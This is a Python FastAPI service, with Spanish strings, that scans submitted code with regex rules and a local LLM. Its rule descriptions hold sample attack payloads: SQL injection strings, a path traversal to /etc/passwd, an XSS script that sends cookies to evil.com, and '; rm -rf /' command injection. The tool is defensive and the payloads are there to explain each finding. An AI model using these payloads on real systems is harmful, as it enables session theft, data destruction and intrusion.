from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import StreamingResponse
from pydantic import BaseModel
import httpx
import json
import re

app = FastAPI(title="Code Security Reviewer")

app.add_middleware(
    CORSMiddleware,
    allow_origins=["http://localhost:3000"],
    allow_methods=["*"],
    allow_headers=["*"],
)

OLLAMA_URL = "http://ollama:11434"
MODEL = "codellama:7b"

STATIC_RULES = [
    {
        "id": "static_sqli",
        "title": "Posible inyección SQL",
        "type": "SQLi",
        "severity": "CRÍTICO",
        "pattern": r"(execute|query|executeQuery)\s*\([^)]*\+[^)]*\)|['\"]SELECT.+WHERE.+['\"].*\+",
        "description": "Se detecta concatenación de strings en una query SQL, patrón clásico de SQLi.",
        "exploit": "Un atacante puede inyectar ' OR '1'='1 para bypassear la autenticación o extraer datos.",
        "fix": "Usa consultas parametrizadas: cursor.execute('SELECT * FROM users WHERE name = ?', (username,))"
    },
    {
        "id": "static_secret",
        "title": "Credencial o token hardcodeado",
        "type": "Secrets",
        "severity": "ALTO",
        "pattern": r"(password|passwd|secret|token|api_key|apikey|DB_PASS)\s*=\s*['\"][^'\"]{4,}['\"]",
        "description": "Se detecta una credencial o token hardcodeado directamente en el código fuente.",
        "exploit": "Cualquiera con acceso al repositorio o al binario puede extraer la credencial.",
        "fix": "Usa variables de entorno: os.environ.get('SECRET_TOKEN')"
    },
    {
        "id": "static_debug",
        "title": "Modo debug activo en producción",
        "type": "Otro",
        "severity": "MEDIO",
        "pattern": r"debug\s*=\s*True",
        "description": "El modo debug expone stack traces, variables internas y puede habilitar una consola interactiva.",
        "exploit": "Un atacante puede ver errores detallados del sistema y en Flask ejecutar código arbitrario via Werkzeug debugger.",
        "fix": "Elimina debug=True o usa: app.run(debug=os.environ.get('DEBUG', False))"
    },
    {
        "id": "static_path",
        "title": "Path traversal potencial",
        "type": "PathTraversal",
        "severity": "ALTO",
        "pattern": r"(open|path\.join|readFile|sendFile)\s*\([^)]*request\.(args|params|body|query|getParameter)",
        "description": "Se usa input del usuario directamente para construir rutas de ficheros.",
        "exploit": "Un atacante puede usar '../../../etc/passwd' para leer ficheros arbitrarios del sistema.",
        "fix": "Valida y sanitiza la ruta: usa os.path.basename(filename) y una whitelist de extensiones permitidas."
    },
    {
        "id": "static_xss",
        "title": "XSS reflejado potencial",
        "type": "XSS",
        "severity": "ALTO",
        "pattern": r"(println|print|write|render_template_string|innerHTML)\s*\([^)]*\+[^)]*\)",
        "description": "Se detecta input del usuario concatenado directamente en la respuesta HTML.",
        "exploit": "Un atacante puede inyectar <script>document.location='https://evil.com?c='+document.cookie</script>",
        "fix": "Escapa el output: usa html.escape(username) en Python o textContent en lugar de innerHTML en JS."
    },
    {
        "id": "static_cmdi",
        "title": "Command injection potencial",
        "type": "Otro",
        "severity": "CRÍTICO",
        "pattern": r"(exec|system|popen|spawn|Runtime\.getRuntime\(\)\.exec)\s*\([^)]*\+",
        "description": "Se ejecutan comandos del sistema con input del usuario sin sanitizar.",
        "exploit": "Un atacante puede inyectar ; rm -rf / o ; cat /etc/passwd para ejecutar comandos arbitrarios.",
        "fix": "Nunca uses input del usuario en comandos del sistema. Usa subprocess.run(['ping', ip], shell=False)"
    },
]

def static_analysis(code: str) -> list:
    findings = []
    for i, rule in enumerate(STATIC_RULES):
        if re.search(rule["pattern"], code, re.IGNORECASE):
            findings.append({
                "id": i + 1,
                "title": rule["title"],
                "type": rule["type"],
                "severity": rule["severity"],
                "line": None,
                "description": rule["description"],
                "exploit": rule["exploit"],
                "fix": rule["fix"],
                "source": "static"
            })
    return findings

SYSTEM_PROMPT = """Eres un experto en ciberseguridad. Analiza el código y busca vulnerabilidades NO detectadas aún.
Devuelve ÚNICAMENTE JSON válido con este formato exacto, sin texto adicional:
{
  "summary": "resumen breve",
  "risk_level": "CRÍTICO|ALTO|MEDIO|BAJO|SEGURO",
  "findings": [
    {
      "id": 99,
      "title": "nombre vulnerabilidad",
      "type": "SQLi|XSS|IDOR|Secrets|CSRF|Auth|PathTraversal|CVE|Otro",
      "severity": "CRÍTICO|ALTO|MEDIO|BAJO",
      "line": null,
      "description": "qué está mal",
      "exploit": "cómo se explotaría",
      "fix": "código o explicación del fix"
    }
  ]
}
Si no encuentras vulnerabilidades adicionales devuelve findings como array vacío."""

class CodeRequest(BaseModel):
    code: str
    language: str

@app.get("/health")
async def health():
    return {"status": "ok"}

@app.on_event("startup")
async def warmup():
    try:
        async with httpx.AsyncClient(timeout=30.0) as client:
            await client.post(
                f"{OLLAMA_URL}/api/generate",
                json={"model": MODEL, "prompt": "hi", "stream": False}
            )
    except:
        pass

@app.post("/analyze")
async def analyze(request: CodeRequest):
    static_findings = static_analysis(request.code)

    async def stream():
        # 1. Hallazgos estáticos inmediatos
        yield json.dumps({"type": "static", "findings": static_findings}) + "\n"

        # 2. Stream de tokens de la IA
        prompt = f"Lenguaje: {request.language}\n\nYa detectadas: {[f['title'] for f in static_findings]}\n\nBusca vulnerabilidades ADICIONALES en:\n```{request.language}\n{request.code}\n```"

        full_response = ""
        try:
            async with httpx.AsyncClient(timeout=300.0) as client:
                async with client.stream(
                    "POST",
                    f"{OLLAMA_URL}/api/generate",
                    json={
                        "model": MODEL,
                        "system": SYSTEM_PROMPT,
                        "prompt": prompt,
                        "stream": True,
                        "format": "json"
                    }
                ) as response:
                    async for line in response.aiter_lines():
                        if not line.strip():
                            continue
                        try:
                            chunk = json.loads(line)
                            token = chunk.get("response", "")
                            full_response += token

                            # Emitir token por token al frontend
                            yield json.dumps({"type": "token", "token": token}) + "\n"

                            if chunk.get("done"):
                                # Parsear JSON final
                                try:
                                    ai_data = json.loads(full_response)
                                    offset = len(static_findings)
                                    for i, f in enumerate(ai_data.get("findings", [])):
                                        f["id"] = offset + i + 1
                                        f["source"] = "ai"
                                    yield json.dumps({"type": "ai", "data": ai_data}) + "\n"
                                except:
                                    yield json.dumps({"type": "ai", "data": {"summary": "Análisis completado", "risk_level": "MEDIO", "findings": []}}) + "\n"
                        except:
                            continue

        except Exception as e:
            yield json.dumps({"type": "error", "message": str(e)}) + "\n"

    return StreamingResponse(stream(), media_type="application/x-ndjson")
